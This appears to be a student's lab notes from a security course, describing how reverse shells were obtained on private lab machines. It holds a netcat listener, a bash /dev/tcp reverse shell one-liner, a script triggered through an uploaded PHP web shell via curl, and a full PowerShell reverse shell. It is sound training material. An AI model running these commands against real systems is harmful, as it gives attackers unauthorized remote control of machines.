First I had to ssh into sec-335-rocky at 10.0.17.200 using FirstName.Lastname@cyber@ IP address in this case `_FirstName_._Lastname_@cyber@ 10.0.17.118` using my **cyber.local passwd**

on the kali vm I used the command `nc -nlvp _Port_` `nc -nlvp 4449` to listen for a connection

Using the command `/bin/bash -i >& /dev/tcp/_IPaddress_/_Port_ 0>&1` in this lab ==>
`/bin/bash -i >& /dev/tcp/10.0.17.118/4449 0>&1` This will grant the Kali vm remote access

_______________________
### Pippin connection

the script **al.sh** containing: `/bin/bash -i >& /dev/tcp/10.0.99.49/4449 0>&1` was created, `chmod 777 al.sh` (to give it permissions), this was then uploaded to Pippin using ftp.

once again `nc -nlvp 4449` was used to listen 
using a browser `http://10.0.5.25/upload/al.php?cmd=/bin/bash+al.sh` could be entered to execute the script or `curl -X GET "http://10.0.5.25/upload/al.php?cmd=./al.sh"` from the cmd line

To do this same connection to the windows vm

```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.159',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; 
while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = 
(iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = 
([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

https://highon.coffee/blog/reverse-shell-cheat-sheet/